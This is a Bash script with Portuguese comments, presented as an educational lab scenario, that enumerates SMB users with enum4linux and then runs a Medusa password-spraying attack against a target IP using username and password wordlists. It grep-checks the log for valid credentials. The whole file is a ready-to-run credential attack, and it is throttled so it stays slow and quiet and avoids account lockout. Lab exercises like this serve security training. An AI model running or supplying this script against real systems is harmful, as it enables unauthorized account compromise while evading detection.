#!/usr/bin/env bash
#
# Cenário C — Password spraying em SMB com Medusa
# Uso educacional em laboratório controlado. NÃO use sem autorização.
#
# Password spraying: POUCAS senhas contra MUITOS usuários (evita bloqueio).
#
# Uso: ./forca-bruta-smb.sh <IP_DO_ALVO>
#

set -euo pipefail

ALVO="${1:-192.168.56.20}"
USUARIOS="wordlists/usuarios.txt"
SENHAS="wordlists/senhas-spray.txt"
LOG="logs/smb-spray.log"

mkdir -p logs

echo "[*] Passo 1: enumerando usuários SMB em ${ALVO}..."
enum4linux -a "${ALVO}" | tee logs/enum4linux.log || echo "[!] enum4linux indisponível, pulando."

echo "[*] Passo 2: password spraying SMB (-t 1 = lento e silencioso)"
medusa \
  -h "${ALVO}" \
  -U "${USUARIOS}" \
  -P "${SENHAS}" \
  -M smbnt \
  -t 1 \
  -v 6 \
  -O "${LOG}"

echo "[*] Concluído. Log salvo em ${LOG}"
grep "ACCOUNT FOUND" "${LOG}" || echo "[!] Nenhuma credencial válida encontrada."
